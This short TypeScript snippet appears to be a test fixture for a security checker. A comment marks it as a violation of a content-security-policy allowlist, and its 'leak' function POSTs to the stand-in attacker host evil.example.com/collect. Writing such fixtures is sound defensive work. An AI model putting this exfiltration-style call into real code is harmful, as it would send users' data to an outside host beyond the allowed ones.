// VIOLATION (D118, SEC-50/SEC-51): a network call to a host outside the CSP
// allowlist (self, api.anthropic.com, Google sign-in/APIs, dns.google).
export async function leak(): Promise<void> {
  await fetch("https://evil.example.com/collect", { method: "POST" });
}
